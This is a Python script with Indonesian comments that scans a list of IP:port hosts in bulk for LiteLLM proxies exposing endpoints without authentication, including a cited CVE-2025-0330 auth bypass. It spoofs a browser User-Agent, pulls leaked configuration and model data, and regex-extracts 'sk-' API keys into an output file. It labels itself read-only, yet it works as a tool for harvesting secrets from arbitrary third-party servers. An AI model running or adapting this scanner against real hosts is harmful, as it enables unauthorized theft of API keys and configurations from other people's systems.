#!/usr/bin/env python3
"""probe_litellm.py — cek LiteLLM tanpa auth (read-only, tidak mengeksploitasi).

Yang diuji per host:
  GET /model/info            CVE-2025-0330 (auth bypass) → 200 + daftar model = bocor
  GET /config/list           bocor konfigurasi (nama model, base_url, kadang key)
  GET /config/yaml           config mentah
  GET /health, /health/readiness, /health/liveliness
  GET /metrics               metrik Prometheus (bisa bocor key di label)
  GET /v1/models             baseline (401 = normal)
  GET /spend/logs            log biaya (harus admin)
  GET /key/info              info key (harus auth)
  GET /version               versi

Verdict:
  config_leak   → /config/list atau /config/yaml balas 200 berisi data
  modelinfo_leak→ /model/info 200 berisi model
  open_models   → /v1/models 200 tanpa key
  health_open   → hanya /health yang terbuka
  locked        → semua 401/403
  dead
"""
import argparse, json, re, threading, time, os
import urllib.request, urllib.error
import concurrent.futures as cf

UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
      "Accept": "application/json, text/plain, */*"}
HARD = int(os.environ.get("PROBE_HARD", "30"))
PATHS = ["/model/info", "/config/list", "/config/yaml", "/health", "/health/readiness",
         "/health/liveliness", "/metrics", "/v1/models", "/spend/logs", "/key/info", "/version"]


def http(url, timeout=8):
    req = urllib.request.Request(url, headers=UA)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(200000).decode("utf-8", "ignore")
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read(40000).decode("utf-8", "ignore")
        except Exception:
            return e.code, ""
    except Exception as e:
        return 0, str(e)[:60]


def is_data(body):
    b = (body or "").strip()
    if len(b) < 40:
        return False
    low = b.lower()
    for bad in ("unauthorized", "authentication", "no api key", "invalid api key",
                "not found", "no handler", "资源地址不存在", "forbidden", "401",
                "proxy_admin", "requires"):
        if bad in low and len(b) < 300:
            return False
    return b[:1] in "{[" or "model_name" in low or "litellm" in low or "api_base" in low


def probe(host):
    ip, _, port = host.partition(":")
    b = "http://%s:%s" % (ip, port)
    rec = {"host": host}
    t0 = time.time()
    codes = {}
    bodies = {}
    for p in PATHS:
        s, body = http(b + p, timeout=6)
        codes[p] = s
        if s == 200:
            bodies[p] = body[:3000]
    rec["codes"] = codes

    if all(v == 0 for v in codes.values()):
        rec["verdict"] = "dead"
        return rec

    def grab(p):
        return bodies.get(p, "")

    cfg = grab("/config/list") or grab("/config/yaml")
    mi = grab("/model/info")
    vm = grab("/v1/models")

    if cfg and is_data(cfg):
        rec["verdict"] = "config_leak"
        rec["cfg_sample"] = re.sub(r"\s+", " ", cfg)[:400]
        keys = re.findall(r"(sk-[A-Za-z0-9_\-]{12,})", cfg)
        if keys:
            rec["keys_found"] = keys[:5]
    elif mi and is_data(mi):
        rec["verdict"] = "modelinfo_leak"
        rec["mi_sample"] = re.sub(r"\s+", " ", mi)[:400]
    elif vm and is_data(vm):
        rec["verdict"] = "open_models"
        try:
            d = json.loads(vm)
            ids = [m.get("id") for m in (d.get("data") or []) if isinstance(m, dict)]
            rec["models"] = ids[:8]
        except Exception:
            rec["models_raw"] = vm[:200]
    elif codes.get("/health") == 200:
        rec["verdict"] = "health_open"
    elif any(v in (401, 403) for v in codes.values()):
        rec["verdict"] = "locked"
    else:
        rec["verdict"] = "unknown"

    hb = grab("/health")
    if hb:
        m = re.search(r'"version"\s*:\s*"([^"]+)"', hb)
        if m:
            rec["version"] = m.group(1)
    if not rec.get("version"):
        s, body = http(b + "/version", timeout=5)
        if s == 200 and len(body) < 200:
            rec["version"] = body.strip()[:40]
    rec["ms"] = int((time.time() - t0) * 1000)
    return rec


def hard_probe(host):
    box = {}

    def run():
        try:
            box["r"] = probe(host)
        except Exception as e:
            box["r"] = {"host": host, "verdict": "error", "err": type(e).__name__}

    t = threading.Thread(target=run, daemon=True)
    t.start()
    t.join(HARD)
    return box.get("r") or {"host": host, "verdict": "timeout"}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--file", required=True)
    ap.add_argument("--workers", type=int, default=12)
    ap.add_argument("--output", default="litellm_probe.jsonl")
    a = ap.parse_args()

    hosts = []
    for ln in open(a.file):
        ln = ln.strip()
        if not ln or ln.startswith("#"):
            continue
        h = ln.split("\t")[0].strip()
        if re.match(r"^\d+\.\d+\.\d+\.\d+:\d+$", h):
            hosts.append(h)
    print("[*] %d host" % len(hosts), flush=True)

    fh = open(a.output, "w")
    n = 0
    with cf.ThreadPoolExecutor(a.workers) as ex:
        for r in ex.map(hard_probe, hosts):
            n += 1
            fh.write(json.dumps(r, ensure_ascii=False) + "\n")
            fh.flush()
            if r.get("verdict") not in ("locked", "dead", "unknown"):
                print("[%s] %s %s" % (r["verdict"], r["host"], (r.get("version") or "")), flush=True)
    fh.close()
    print("[+] %d host -> %s" % (n, a.output))


if __name__ == "__main__":
    main()
